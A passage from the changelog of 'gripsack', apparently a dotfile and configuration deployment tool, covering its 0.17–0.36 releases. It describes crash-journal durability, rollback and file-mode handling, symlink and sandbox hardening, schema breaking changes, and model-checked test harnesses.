- **Cross-module `needs` actually orders work**, including subset applies.
  These are scheduling-only edges, not runtime/build roles or PATH exports.
  Activation targets, self-qualified refs and mixed graph cycles fail early.
- **Shell outputs are enforced**, like structured-run outputs. Warm preview
  uses the same concrete source construction and artifact identity as apply.
- **Private-file takeover records the identity actually written**. Content
  updates retain acquired permissions; source execute-bit changes do not
  grant read/write access. Store verification checks source executability
  and the receipt's mode domain; older private-copy receipts stay valid
  instead of letting repair delete healthy retained payloads.
  Template rollback restores exact permissions, even with unchanged bytes.
- **EXDEV publication syncs final permissions before publishing**; directory
  creation and publication participate in the durability boundary.

### Changed

- **Breaking alpha cutover to IR v3**: inert module/step `retries` fields
  are removed, not silently ignored. Update pinned `@gripsack/core` to
  `^0.36.0`, or use the embedded frontend. v1/v2 schemas remain historical;
  lockfiles and generations remain readable.
- Build/custom-shell/run steps are explicitly **cached artifact recipes**.
  Outputs are postconditions, not an "always run" switch. Use activation
  hooks for repeatable effects. Cross-module needs are module-granular.

### Internal

- Debug-only persistence matrix: every recorded cut in apply/deploy,
  apply/prune, rollback/deploy, rollback/prune and forced-copy scenarios,
  with I/O errors, abrupt process loss and subsequent user drift. A separate
  Rust trace model checks ordering and rejects the old chmod-after-fsync
  sequence; this is not a physical power-loss simulator.
- Cohesive lifecycle, producer and verification modules; flow tests split
  by invariant; filesystem/journal unit suites separated from production.

## [0.35.0] — 2026-09-06

Build closures (plan/0039) — a build dependency is no longer a
deployed one.

### Added

- **`dep(name, { for: "build" })`** — build-only dependencies are
  fetched and stored, never deployed merely to serve a compile.
  Build/custom/run steps prepend the transitive closure's `bin/`
  directories to PATH and receive `GRIP_DEP_<NAME>` store roots.
  Any runtime incoming edge still requires normal deployment.
- **Payload receipts and retained-history GC** — build-only manifest
  records keep verification receipts but no destinations, activation
  intents, or profile exports. Consumers record `build_closure`; all
  retained generations pin those paths until GC prunes that history.
- **Fresh dependency pins reach consumers immediately** — a cold
  apply followed by a warm one reuses the artifact; direct or
  transitive pin changes rebuild it. Rollback never rebuilds.
- Unknown `for` values receive source-labeled **E122** diagnostics.
  Ambiguous normalized `GRIP_DEP_*` names are rejected with **E123**.

### Changed

- **Breaking alpha cutover to IR v2** — `Dependency.for` replaces
  `edge`; the core accepts v2 only and rejects v1 before field
  decoding. The v1 schema remains historical documentation.
  Lockfiles and persisted generations remain readable.
- **`dep()` takes an options object** —
  `dep("rust", "build")` becomes `dep("rust", { for: "build" })`.
  `dep("git")` still defaults to runtime. Update pinned
  `@gripsack/core` to `^0.35.0` or remove the pin to use the embedded
  frontend. Core and TypeScript 0.35.0 ship together.

## [0.34.0] — 2026-09-06

The journey harness (plan/0038) — stateful property tests of user
time, and the bug it caught on its first day.

### Fixed

- **`store verify` no longer reports false corruption on preserved
  entries** — a preserved-drift record describes an OBSERVATION, not
  a store deployment; verify skips it. Found by the harness, covered
  by it.

### Internal

- `e2e/test_journey.py`: seeded random declare/apply/drift/take-over/
  undeclare/respell/rollback/update journeys against the real binary,
  with a per-destination expectation model (0029 §2 drift and prune
  semantics included) and system oracles (check, store-verify,
  generation monotonicity) after every step. Five fixed seeds; a red
  run prints its op trace.

## [0.33.0] — 2026-09-06

Rollback activation (plan/0037) — the roadmap's rollback-adapters
item, prioritized after the 0.31.0 review.

### Changed

- **`grip rollback` restores the RUNNING environment** — the target
  generation's recorded intents (service restarts, cache refreshes,
  custom hooks) re-run after the flip, durable through the same
  pending record apply uses: a kill mid-rollback-adapters resumes
  them on the next run. Modules the rollback undeclares fire their
  `on_remove` hooks. Adapter failures warn, never un-rollback.

## [0.32.0] — 2026-09-06

The fb11aaf external-review round (plan/0035) — the first review
against the shared-op architecture. Ownership identity is canonical
everywhere, verification has receipts, and `cargo install` works.

### Fixed

- **A spelling-only declaration change no longer deletes the file** —
  the manifest records the canonical destination key next to the
  declared spelling; prune, rollback, lineage, and `why-owns` all key
  on it. The reviewer's headline defect.
- **A failed verifier fails every retry** — store presence is not a
  receipt: verification runs unless a COMMITTED generation verified
  the identical produced state with identical checks; the receipt
  rides the manifest.
- **A typo'd module field (`confg:`) fails eval with a
  did-you-mean** — the TypeScript constructor rejects unknown fields
  at runtime, so a typo can never lower to an empty desired state and
  prune your files.
- **A dependency's pin update rebuilds its consumers** — the build
  key incorporates the dependency's RESOLVED identity (transport
  hash, tree hash, version), not just its declaration.
- **The activation-record write is inside the transaction boundary**
  — a failure between the first mutation and the flip compensates;
  an unreadable record blocks new mutations.
- **`cargo install gripsack` and the mise cargo route work** — the
  frontend is vendored into the crate as generated Rust (no
  build-time read of the repo tree); packaging CI asserts it.
- **Preview is read-only and accurate** — plan creates no
  directories, a satisfied owned link reads satisfied, and a deferred
  fetched destination is never shown as a prune.
- **Explicit steps carry their payload sources** — overlay and
  identity walk the normalized step graph; cross-phase `needs` that
  can't be honored are E121 at check (post-deploy effects belong in
  activate hooks).
- **`on_remove` hooks fire at removal, not install** — triggers
  survive expansion, and a removed module's hooks run from the
  previous generation's record.
- **Repo build env can't redefine operator policy** — `[eval] env`
  rejects `GRIPSACK_*` (a reserved namespace) and applies after
  runtime selection.
- **Store publication fsyncs the staged tree recursively** before the
  rename — payload bytes are durable before the final name exists,
  on the same-filesystem path too.

### Internal

- `DeployedEntry` fields are typed: `from`/`key` are paths, `hash` is
  a `ManifestHash` (constructible only from the typed producers),
  `prior` is the enum. The reviewer's `DestinationKey` ask, landed.
- Module runs take a named `ModuleInputs` bundle — no more
  nine-positional-argument signatures.

## [0.31.0] — 2026-09-06

The VM-level model harness (plan/0034's explorer extension, landed).

### Internal

- `ops/model.rs`: enumerated abstract states (absent / file at three
  modes / foreign symlink × desired content × manifest lineage ×
  take-over) are materialized onto a real filesystem, planned with
  the shipped `plan_entry_op`, and executed with the shipped
  `execute_op` — 560 cases, checked: the planner's decision IS the
  algebra's answer (plan_copy/plan_link), and the executed op lands
  exactly its recorded intent. Plan/apply agreement now has a
  machine-checked floor, not just a by-construction argument.

## [0.30.0] — 2026-09-05

One shared operation list (plan/0034) — the architecture the 0.27.0
review called for: `ts → IR → ops → execute`. One planner computes the
destination operations; `grip plan` renders it, apply executes it,
rollback plans with the target generation's manifest as the desired
state. Plan/apply agreement is by construction.

### Changed

- **`grip plan` renders the operation list apply executes** — the
  separate preview engine is gone. Drifted destinations preview as
  "drifted — kept (apply preserves)" instead of the old "(update)"
  lie, and run/shell-step modules always show their opaque effects.
- **Rollback plans through the same planner** — the Transition
  machinery and the separate restore path are deleted; `plan_copy`'s
  three-way is the rollback drift rule.

### Internal

- New `ops` module: the ISA (`Op`, kinds, authority, provenance),
  the codegen (planners over the one observation), and the executor
  (journal precondition → write → postcondition). The lineage
  explorer continues to drive the shipped decision functions, now
  through the op authority branches.
- apply's deploy and prune phases and rollback's planner are thin
  drivers over it; `diff_section`'s parallel compare logic is
  deleted.

## [0.29.0] — 2026-09-05

The 0.27.0 external-review round (plan/0033) — confidentiality of
adopted secrets, evaluation-grant scoping, and plan/apply agreement.

### Changed

- **Take-over preserves a private file's mode** — adopting a 0600
  secret keeps it 0600, live AND in the prior blob store (blobs land
  0600; `$GRIPSACK_HOME/prior` is 0700). Adoption is not a fresh
  deploy; repo-driven exec changes still apply afterward.
- **The deliberate-pin read grant is validated** — a
  `node_modules/@gripsack/core` symlink earns its eval read grant
  only when the resolved target proves it IS a `@gripsack/core`
  package (`package.json` name). A planted symlink to arbitrary
  outside content no longer enlarges the sandbox.
- **Step `needs` order execution** — a consumer declared before its
  producer runs after it; cross-module step refs (`other:done`,
  `other:step`) fold into the module DAG; cycles are E120 at check.
- **`grip plan` runs the full validation pipeline** — linters, source
  checks, and physical-destination uniqueness (E119) gate plan the
  same as check/apply; modules with opaque run/shell steps are marked
  "may change the system", never rendered as silent no-ops.
- **Preserved drift blocks a mode switch** — redeclaring a preserved
  tracked copy as an owned symlink refuses instead of overwriting
  the user's edit. The lineage explorer now models the owned-link
  branch (driving the shipped `plan_link`) and mode changes.

### Fixed

- **Executable rollback restores** — rolling back across versions of
  a 0755 tracked copy restores the right bytes (0.27 compared
  identities across domains and kept the newer content).
- **Private merge files roll back** — updating a managed block in a
  0600 file then rolling back no longer reports a phantom change.
- **Adoption codegen** — digit-leading names and quote/backslash
  filenames produce valid TypeScript (idents prefixed, every
  interpolated string JSON-quoted).

## [0.28.0] — 2026-09-05

Durable activation hooks (plan/0032) and a legacy-purged, fully typed
identity layer.

### Changed

- **Activation hooks are durable** — the pending intent record
  (`$GRIPSACK_HOME/activation.json`) is written BEFORE the generation
  flip, so a kill between the flip and the adapters (or mid-adapters)
  no longer silently skips your service restarts and cache refreshes:
  the next run resumes them. The protocol is model-checked in TLA+
  (`specs/Activation.tla`, TLC in CI; the pre-0.28 shape fails the
  NoSilentSkip invariant as a kept mutant).
- **Intents may run twice across a crash** — they are idempotent
  refreshes by contract; write `customHook` scripts idempotent.
  A record naming a generation that never became current is
  discarded, never run.
- **Recovery notes are typed** — `grip rollback` output and the
  interrupted-run report distinguish severities (a kept post-crash
  edit warns) instead of flattening to strings.

### Removed (alpha hygiene — no legacy homes exist)

- The pre-0.23 journal marker compatibility path and its `format`
  field: a marker missing `previous_generation` now fails closed at
  parse (torn/corrupt), never mistaken for a fresh-machine run.
- The 0.26-compatible exec-bit identity preimage: identities are
  uniformly mode-aware. Homes written by ≤0.27 read drifted once;
  `grip apply --take-over` re-pins.
- Journal priors always carry a mode; manifests' `Prior` is now the
  enum shape (`file`/`symlink` variants, no `content: Option`).

### Internal

- The identity domains are typed end to end: `PayloadHash` /
  `BytesHash` / `FileIdentity` newtypes, `ObjectIdentity` and
  `Intended` at the journal boundary. The pass caught three latent
  domain mixups (prune authority, store-verify, rollback compares) —
  each is an e2e-covered fix now.
- The legacy counterexample plumbing left the transaction model
  (Rust harness AND the TLA+ `MODE="legacy"` branch); mutation
  calibration keeps the harness honest, plan/0028 keeps the record.

## [0.27.0] — 2026-09-05

Mode-aware identity (plan/0031 — completes 0026 §7 and 0030 #17) —
the full permission mode joins the manifest and journal identity:
chmod-only drift is detected, and rollback restores modes exactly.

### Changed

- **Chmod-only drift is drift** — a tracked copy whose mode changed
  without a content change is preserved-and-warned on the next apply,
  never silently reverted and never treated as satisfied.
- **Rollback restores the exact mode** — the manifest records each
  deployed file's landed mode and rollback re-applies it (the crash
  journal has done this since 0.24; the generation path now matches).
- **Deterministic landing modes** — fresh templates and merge-created
  files land 0644 absolutely instead of `0666 & ~umask`; the
  journaled precondition no longer depends on the process umask.
  (Behavior change only for fresh creates under a non-022 umask.)
- **A take-over lands the managed mode** — the absorbed file is ours
  after a take-over; it gets the 0644/0755 rule like any deploy
  instead of keeping the foreign file's mode.
- **E119 diagnostics** — the physical-destination-alias gate
  (0.26.0) reports with a stable code, both spellings, spans on both
  module declarations, and a help line, in `check` and `apply`.

### Upgrade notes

Seamless: the identity preimage for 0644/0755 is byte-identical to
0.26's exec-bit form, so existing homes read satisfied — no spurious
drift, no mass re-deploy.

### Internal

- The lineage explorer models destination ALIASES (two spellings of
  one physical cell — the E119 gate contract is now a checked model
  property: an aliased run cannot mutate anything) and chmod drift
  (`ExternalChmod`), still driving the shipped decision functions.
- `journal.rs` and `deploy.rs` split into module directories
  (marker/recover/model; restore/remove) — no more >1000-line files.
- The recovery classifier takes a named `RecoveryFacts` struct.

## [0.26.0] — 2026-09-05

Canonical destinations and hardened transaction identity
(plan/0030, sixth fresh-eyes audit) — one physical file now has one
identity everywhere gripsack looks, and the crash/ownership
protocols gained their last proven-unsound edge cases.

### Changed

- **Destination aliases are rejected before any mutation** —
  `~/.x`, `$HOME/.x`, `/home/me/.x`, and a path through a symlinked
  ancestor are one directory entry; declaring two spellings (even
  across modules) is now a hard `grip check`/`apply` error instead
  of a silent double-transition of one object. E111 also fires for
  duplicates inside a single module, which previously slipped
  through and double-journaled the destination.
- **A second `--take-over` no longer rebases the restore point** —
  the drifted bytes are still captured for crash recovery, but the
  manifest keeps the epoch's FIRST pre-adoption origin: undeclare
  restores what was there before gripsack ever touched the file.
- **Renaming a module keeps full lineage authority** — rename plus
  content change applies as an authorized update (no more
  preserved-as-foreign), and undeclare after a rename still
  restores the origin.
- **Tracked copies own the executable bit** — a fresh 0755 deploy
  lands executable, the next apply is satisfied instead of
  flip-flopping, and an exec-bit change from the repo applies.
- **Pre-0.23 journal run markers refuse closed** — the old
  direction rule is model-proven unsound for the markers 0.22
  wrote; recovery now stops with guidance instead of guessing.
- **Store hardening** — `current` resolving outside
  `$GRIPSACK_HOME/generations` is corruption (error, not a
  generation); manifests reject `from` paths that escape the store
  (`../x`, absolutes) and duplicate destinations across ALL
  ownership modes; the intra-apply race (an external write between
  drift check and mutation) is aborted, never clobbered.

## [0.25.0] — 2026-09-05

Ownership lineage and authorized transitions (plan/0029, fifth
fresh-eyes audit) — the state-representation round: observed user
bytes can no longer become overwrite authority, and the pre-adoption
origin rides the whole ownership epoch. The ownership algebra joins
the crash protocol in the model harness (Rust explorer driving the
real `plan_copy`, plus `Ownership.tla` alongside `Transaction.tla`).

### Fixed

- **The pre-adoption origin is no longer dropped by the next ordinary
  apply.** `prior` is carried forward per destination across every
  generation — module renames included — and stays pinned against gc
  until the epoch ends by restore. (0.24 attached it to one deployment
  result; an origin could vanish and be gc'd.)
- **Preserved drift never promotes to authority.** A kept drifted or
  foreign file is recorded with `preserved_drift`; repeated applies
  keep it until you converge by hand (write the desired content) or
  take over explicitly. Previously the observed hash became the
  recorded deployment, so the NEXT apply overwrote your bytes.
- **Undeclaring a drift-kept module no longer deletes your file** —
  the recorded observed hash used to pass prune's intact check.
  Preserved-drift entries are never pruned or rolled back over.
- **`grip adopt` captures the origin even when content matches** — a
  file adopt's scoped take-over set named `dest/dest-basename` and
  never matched; and `--take-over` now opens the epoch before the
  satisfied check, since content-equal adoption still needs the prior.
- **Every journaled mutation carries a precondition** — the live
  object must equal what the drift decision saw (absent counts), or
  the run aborts retryably instead of clobbering a write that landed
  in between. Merge re-derives its splice from the latest foreign
  content at the mutation boundary.
- **Recovery verifies its own work** — a restore is re-read and must
  equal the prior identity before the journal entry may be dropped;
  failed removals and failed link reads propagate instead of reading
  as absence.
- **Foreign or dangling symlinks at copy/template destinations refuse**
  (or take over, capturing the link as prior) — `exists()` used to
  follow links, reading a dangling link as "absent" and losing its
  identity.
- **Store integrity is proven, not named** — prior blobs recompute on
  reuse (a corrupt blob quarantines aside); rollback preflight
  verifies each module's `tree256` against the actual tree.
- **`current` must resolve under `$GRIPSACK_HOME/generations/<N>`**
  with N matching — `current -> /tmp/42` is corruption, not a
  generation. Owned-link intactness compares the EXACT expected store
  target, not "somewhere under gripsack".
- **Persisted-generation validation and merge semantics agree** —
  merge blocks validate per (destination, module); several modules may
  own blocks in one file, and publish validates what load would
  reject.
- **High-water moves before the rename** and a post-commit cleanup
  failure reports "generation N active; cleanup pending" instead of a
  failed apply.

## [0.24.0] — 2026-09-04

Provable transactions and validated generations (plan/0027, fourth
fresh-eyes audit). The two principles of this release: a transaction
never commits a destination that didn't reach its declared state, and
persisted state is never treated as absent because it couldn't be
read.

### Fixed

- **Transactions verify their postcondition.** Every journaled
  mutation re-reads the destination through the pinned capability
  afterward and requires live == intended — a helper returning success
  without producing the state now fails the run (and compensation
  restores the prior) instead of committing a lie. The bool-returning
  removal/restore helpers are `Result`: an I/O failure no longer
  reads as "drifted, kept".
- **GC fails closed.** An unreadable `generations/` inventory errors
  instead of collecting the active generation's store objects; the
  current generation must be present in the inventory and every
  retained manifest must validate before a deletion plan exists.
- **Persisted generations are strictly validated** at the one
  boundary (`read_manifest`): embedded number must equal the
  directory, destinations unique (case-folded, E111 applies to
  history), content hashes well-formed, store paths confined to
  `$GRIPSACK_HOME/store`. A current generation whose manifest is
  unreadable now blocks apply and rollback instead of planning
  without the authoritative state.
- **A generation publishes as one immutable object** — manifest and
  env profile stage under `generations/.staging-<N>` and rename in
  no-clobber; a failed apply leaves nothing visible. Rollback only
  backfills a MISSING profile (pre-0.22 history), never rewrites a
  generation.
- **Generation IDs never reuse, even across GC of the tip** — a
  durable `generations/high-water` mark drives allocation.
- **The crash journal restores exact file modes** — priors record the
  Unix mode, and recovery writes with it riding the rename
  (temp → chmod → fsync → rename). A 0600 secret replaced by a
  symlink mid-run comes back 0600, not umask-default.
- **Capture, compare, and mutate share one pinned parent capability**
  through prune and rollback helpers — no ambient-path reopens
  mid-transition.

## [0.23.0] — 2026-09-04

Generation identity and path-centric transactions (plan/0026, third
fresh-eyes audit) — the journal now records INTENT, and rollback
plans per destination.

### Fixed

- **Rollback no longer clobbers tracked-copy drift.** Shared
  destinations restore only when live state IS the current
  generation's deployment; live == target is a no-op; anything else
  is preserved with a report line (`kept … your edit stands`).
- **A destination gets exactly one transition per rollback.** The
  pre-0.23 two-pass rollback (prune by module, then restore)
  journaled a renamed module's destination twice — the second entry
  overwrote the true pre-rollback prior, so a killed rollback could
  restore the wrong state. The planner now normalizes both
  generations into destination-keyed maps first.
- **Generation numbers are never reused.** Allocation is
  `max(on-disk, current) + 1`, not `current + 1` — a post-rollback
  apply creates generation 4, not a rewritten 2. `write_manifest`
  refuses an existing generation number outright.
- **Commit detection is exact-equality, not ordering.** The run
  marker carries `previous_generation`; reconcile decides committed
  iff `current == target`, uncommitted iff `current == previous`,
  and refuses to guess otherwise. Roll-FORWARD (`grip rollback` to a
  newer generation) no longer breaks the classification.
- **The intended post-state is journaled BEFORE the mutation** —
  `record` persists prior and intent together; `mark_after` is gone.
  A post-crash user edit is now distinguishable from the mutation
  itself (three-way decide: landed-intact → restore, never-landed →
  nothing to do, neither → user's edit wins).
- **Journal cleanup is two durability barriers** — entries deleted
  and fsync'd, then the marker deleted and fsync'd: marker durably
  gone now implies entries durably gone.
- **Content updates preserve the destination's mode** — an apply
  touching a 0600 secret or 0755 script no longer re-lands it at
  0644&umask.
- **`current` generation readers fail closed** — permission errors,
  I/O failures, and a `current` link that parses to no generation are
  errors, not "no generations" (apply allocates from it; gc protects
  it).
- **Rollback preflights the target generation** — a missing store
  path or entry source aborts before the first mutation.
- **Renaming a merge-block's module moves the block** — block prune
  keys on (module, destination); the old module's block no longer
  lingers as an unowned ghost.

## [0.22.0] — 2026-09-04

Transaction coverage for everything that mutates a destination
(plan/0025, fresh-eyes review of 0.21.1).

### Changed

- **The exported env profile is generation-local** — it now lives at
  `generations/<N>/env/profile.sh`, sourced through
  `$GRIPSACK_HOME/current/env/profile.sh`, so it activates with the
  generation flip on apply AND rollback (previously two asymmetric
  windows existed either side of the flip). **If your rc file sources
  the old `env/profile.sh` path, update it to
  `current/env/profile.sh`** — the old file is removed on the next
  apply. The rc-side path stays stable; it just resolves through
  `current` now.

### Fixed

- **`grip rollback` runs the same journaled transaction as apply** —
  run marker (with an op kind; a rollback's commit condition
  inverts), per-destination entries, flip, commit. A kill mid-
  rollback is recovered by the next run; an ordinary failure restores
  the pre-rollback state before returning.
- **Prune-on-undeclare mutations are journaled.** A kill between
  prune and the flip previously left pruned destinations removed
  under the old generation with no record; reconcile now restores
  them before the run proceeds.
- **The journal drift guard actually matches now.** `decide` compared
  `mark_after`'s identity against the raw sha256 of the destination,
  but deploy has always recorded the canonical bytes hash — the two
  never matched, so recovery *kept* every file entry instead of
  restoring it. Latent since 0.19.0; the unit and e2e tests pinned
  the same wrong pairing, which is why it survived. Found by this
  round's kill-point e2e (real SIGABRT windows, not crafted state).
- **Failed applies and rollbacks compensate through one path** — the
  journal's own reconcile — covering lockfile/prune/manifest/env
  errors after the scheduler, not just scheduler failures.
- **Take-over prior capture fails closed.** `capture_prior` collapsed
  permission/I/O/UTF-8 errors into "no prior existed"; only NotFound
  means absent now, and non-UTF-8 symlink targets refuse the
  take-over (matching the journal's rule). The pre-adoption state is
  the product's central promise; it is never silently unrecoverable.
- **Journal reconcile fsyncs its deletions and fails closed on
  unreadable commit evidence** (run marker, `current`) — permission
  and I/O errors are not "absent" in recovery code.
- **Cross-filesystem (EXDEV) store publishes preserve permissions**
  — the 0.21.0 capability copy path re-created files with default
  modes, dropping exec bits and the store's read-only policy, and
  skipped file/dir fsyncs. Covered by a real two-filesystem test
  (tmpfs → disk).

## [0.21.2] — 2026-09-04

### Fixed

- **`doctor`'s upgrade advice pins the minor line**
  (`@gripsack/core@^0.21.0`), not the exact embedded patch —
  `^0.21.1` cannot resolve when npm's latest is 0.21.0, and the
  frontend doesn't republish on every core patch (plan/0024,
  follow-up caught by smoke-testing the shipped 0.21.1 binary).

## [0.21.1] — 2026-09-04

Review-round fixes (plan/0024) from a real 0.18.1→0.21.0 migration
report.

### Fixed

- **Merge blocks: the scan sees every block a module owns.** A
  duplicate managed block was invisible in steady state, the marker
  `sha=` content guarantee covered only the first block, and a
  drifted first block's repair silently deleted the rest. Apply now
  reconciles to one block and the report names it (`removed N
  duplicate blocks`); prune/rollback remove all of a module's blocks.
- **`plan` compares template and merge entries in deployed terms** —
  rendered bytes and the trimmed block, not the raw repo source that
  could never match — and consults the destination, so `(update)`
  means "apply would write" in both directions: no permanent phantom
  updates, and hand-edited merge blocks (visible from the `sha=`
  marker alone) show as drift instead of `satisfied`.
- **`doctor`'s stale-`@gripsack/core`-pin line is a yellow `warn`,
  not a green `ok`** (the marker replacement was a no-op), and its
  upgrade advice is followable: `@gripsack/core` 0.21.0 is now
  published to npm in lockstep with the embedded frontend.

## [0.21.0] — 2026-09-04

Capability-based filesystem writes (plan/0021), an in-binary SBOM
(plan/0022), and one portability fix (plan/0023).

### Changed

- **E111 case-folds destinations on every host** — the 0.20.0 check
  folded case only when the host reported `os: macos`; it now folds
  unconditionally. The check protects the repo's portability, not
  the current host: a repo written on Linux no longer corrupts on a
  Mac (case-insensitive filesystems treat `~/Foo` and `~/foo` as one
  file). Case-variant destinations were ~always typos anyway.
- **Filesystem writes go through capability-relative paths**
  (plan/0021) — the journal, generation flip, store publishes, and
  deploy destinations now name files relative to a directory handle
  opened once (cap-std/rustix), so a path component swapped between
  gripsack's check and its write cannot redirect the write (TOCTOU).
  No behavior change; every existing unit and e2e test passes with
  its assertions untouched.

### Added

- **In-binary SBOM on every release binary** — release builds now go
  through `cargo auditable`, embedding the full dependency tree into
  `grip` itself. Audit any installed binary directly: `cargo audit
  bin "$(which grip)"`. The release workflow audits the shipped,
  stripped tarball binary and fails the release if the embed is
  missing or an advisory matches.

## [0.20.0] — 2026-09-04

The macOS hardening round + release attestations (plan/0020's two
queued items), plus an e2e harness rebuilt for cross-platform CI.

### Added

- **macOS behavioral CI** — the full 93-test flow suite now runs
  natively on a macOS runner every push (not just release builds):
  APFS rename/symlink semantics, case-insensitive filesystems, and
  Gatekeeper behavior get exercised per-commit, where findings are
  cheap.
- **Signed release attestations** — every release tarball carries
  GitHub build provenance, verifiable with `gh attestation verify
  <tarball> -R gripsack-dev/gripsack`.
- **E111 folds case on macOS hosts** — APFS is case-insensitive by
  default: `~/Foo` and `~/foo` are the same file but distinct
  strings, so two modules could claim one destination and race in
  parallel deploy. The duplicate-destination pass now case-folds
  when the host reports `os: macos` (and says so in the message).

### Fixed

- **Provisioned Deno is Gatekeeper-safe** — the pinned runtime
  download lands with a quarantine xattr on macOS (downloaded
  archive), which can kill or translocate the binary at exec. The
  attribute is stripped best-effort after the sha256 verification
  that already proves the bytes.
- **The e2e timing tests no longer flake on slow runners** — both
  wall-clock assertions (`elapsed < 0.9`, `elapsed < 3.5`) are now
  self-relative: each test measures its own baseline (serial, or
  budget-limited) in the same sandbox and asserts the delta. A slow
  machine slows both sides equally. Both passed on the WSL2 host
  that used to flake them.
- **e2e failures print the grip run log** — the sandbox fixture now
  tails the last 25 JSONL lines of the failed run's log into the
  pytest output (bazel keeps per-test logs for the same reason):
  CI failures on a platform you can't run locally are debuggable
  from the log, not archaeology.

## [0.19.2] — 2026-09-04

- **Journal cleanup is now durable.** `commit_run`/`end_run` fsync the
  journal directory after deletions: a power loss mid-cleanup could
  previously resurrect an entry whose sibling run-marker deletion WAS
  durable — reconcile would then read no marker and restore a
  committed generation's priors. Edge of an edge, but it is the
  invariant (review's fsync point, the one line of the transaction
  protocol 0.19.1 skipped).

## [0.19.1] — 2026-09-03

From an external architecture review — every source-level finding was
verified against the code before fixing (plan/0020 records the full
adopt/reject triage).

### Fixed

- **Crash between the flip and journal cleanup read as a crash before
  it.** The journal had no notion of the generation it belonged to:
  killed after `current` flipped but before cleanup, the next apply
  restored priors the committed generation already owned — a hybrid
  state, the exact invariant the journal exists to prevent. Runs now
  declare their target generation before the first mutation
  (`journal/run.json`); recovery compares it against `current`:
  committed → clean up and the deployed state stands, uncommitted →
  restore. Unit tests pin both crash positions.
- **Corrupt recovery metadata failed open.** An unparseable journal
  entry was silently deleted ("archaeology"). Now it moves to
  `journal/quarantine/` and blocks mutation with the path and the
  remediation in the error — the one structure that recovers user
  files is never shrugged off.
- **A permission error on a destination read as "absent."** Only
  `NotFound` means absent now; recovery could previously have REMOVED
  a destination it could not even read. Non-UTF-8 symlink targets are
  refused loudly instead of recorded lossily (they would have
  restored as a different link).
- **Cross-filesystem store publication copied into the final name.**
  A crash mid-copy left a partial "immutable" path every later publish
  refused. The EXDEV fallback now copies to a temp sibling under the
  store parent (same filesystem) and renames — publish is atomic on
  both paths.
- install.sh resolved the latest release by minor+patch only — 0.99.0
  would have beaten 1.0.0. Major sorts first now.
- Docs: the plugin trust model said a malicious plugin's worst outcome
  is a failed apply — true for the STORE, not the host (plugins run
  with your privileges); "the core never sees credentials" narrowed to
  the actual boundary (evaluation sees none; fetching necessarily
  can).

### Changed

- **`grip plan` labels every mutation's reversibility** (review §10):
  installs/configs print `[reversible: prior state recorded]`,
  activation intents `[best-effort: adapter re-runs, no automatic
  inverse]`, and run/custom-shell steps `[no automatic inverse: runs
  custom code]`. A plan that says what it will do now also says what
  undoing it means.

## [0.19.0] — 2026-09-03

From the third migration report (two hosts, 79 modules — the 0.18.0
breaking upgrade itself was a non-event: every module `already
satisfied`, nothing edited) plus a design addition. **Breaking** (no
legacy format tolerance — alpha, per the no-users policy).

### Fixed

- **E000 now names the module.** A type slip in a module's fields
  (e.g. `fetchStep(id, fetch)` — arguments swapped) surfaced as
  `invalid IR JSON: … at line 1 column 37202` with "this is a
  frontend bug" as the help — no module named, a byte offset nobody
  can act on, and the wrong blame. The parser now re-walks the
  modules individually and reports `invalid IR in module(s) "x",
  "y": …`, with help that points at call sites and the
  `@gripsack/core` pin first. The step builders also gained runtime
  argument guards — a swapped argument throws at the call site with
  the signature and what actually arrived, and the eval stack names
  file:line.
- **`grip doctor` compares the repo's `@gripsack/core` pin against
  the embedded frontend.** The pin doesn't change what runs (the
  deliberate-pin rule) but it is what the editor and `tsc` typecheck
  against — a `^0.17.5` pin happily accepted authoring styles 0.18
  removed. Doctor warns with the exact upgrade command when the pin's
  major.minor is behind (patch drift is npm-normal and stays quiet).
- **A run that repairs a destination now cuts a generation.** An
  owned link swapped back to the store after drift reported real
  work ("✓ linked …") and then summarized `already satisfied` — disk
  changed, no generation, rollback couldn't undo it. Satisfied now
  requires that nothing touched the filesystem.

### Changed

- **Breaking: merge blocks carry their content hash.** The open
  marker is now `# >>> gripsack module=x sha=<16hex> >>>` — the block
  is self-describing: hand-edits inside the markers are detectable
  from the file alone (no generation manifest needed), and the deploy
  report says so: `merged … (hand-edited block regenerated)`. Marker
  matching is one strict grammar (both markers scoped by module, open
  with sha); blocks written by earlier versions are no longer
  recognized and will be re-appended — remove them or re-apply with
  `--take-over`. There is no legacy path: alpha, no users to carry.

## [0.18.1] — 2026-09-02

**Crash recovery for destination mutations (plan/0019).** `apply`
mutates real destinations — owned links, tracked copies, templates,
merge blocks — before the generation flip; a `kill -9` or power loss
in that window used to leave the filesystem between generations with
no record of what to undo. Every deploy mutation is now journaled
(prior state backed up, fsync'd, before the write) and the next
`apply` restores it before doing anything else:

```
  * ⚠ recovered 1 destination(s) from an interrupted run
  a · ~/.config/a/conf.txt unchanged
already satisfied (generation 1)
```

The flip is the commit point — everything it recorded is owned by the
new generation and the journal clears. The drift guard applies on
recovery exactly as everywhere else: a file edited after the crash
keeps the user's bytes (`kept …: changed since the interrupted run —
your edit stands`). Design: plan/0019.

## [0.18.0] — 2026-09-02

**Breaking (frontend DSL): the class authoring style is removed.**
`class X extends Module` / `define(X)` is gone; the data style
(`module("name", { ... })`) is the way to author modules, with
explicit `steps:` for what declarative fields cannot say. For
parameterized families — the one thing subclassing offered —
**use a factory function**; it keeps modules values, keeps the
lockfile-visible declarative fields, and keeps spans pointing at
the call site:

```ts
function langServer(name: string, repo: string) {
  return module(name, {
    fetch: githubRelease({ repo, asset: `${name}-{version}.tar.gz` }),
    install: { [`bin/${name}`]: symlink(`~/.local/bin/${name}`) },
  });
}
```

Why: the class style lowered to step-shaped IR that hid its module
from the lockfile resolver (0.17.14's first migration finding), and
it was a third surface to keep consistent with every pinning,
plan-rendering, and diagnostics change. Modules are values; compose
them. Companion decision: no grouping/alias feature — cosmetic
grouping is a `const` array in your host file, and operational
grouping (when it ships) will be tags, which already gate.

## [0.17.14] — 2026-09-02

From a real two-host migration report and an external review. New
diagnostic E118; no IR schema change.

### Fixed

- **A `steps`-style module was invisible to the lockfile resolver.**
  Converting a module from the declarative style to the class/`steps`
  style — changing nothing else — silently dropped it out of `grip
  update` ("nothing to resolve yet"): it applied unpinned while
  `check`, `plan` and `update` all stayed quiet. The resolver now
  sees a module's single fetch step exactly like its declarative
  `fetch` field, and **E118** refuses a module with several fetch
  steps at check time (the lockfile pins one fetch per module) with
  a hint to split into modules — same-wave modules fetch in
  parallel, so nothing is lost. One consequence of E118: the
  auto-chained multi-fetch DAGs whose install edges could mis-wire
  can no longer be authored silently either.
- **A stale symlink left by an older gripsack blocked the first
  apply after upgrading, forever.** Config deployed straight from
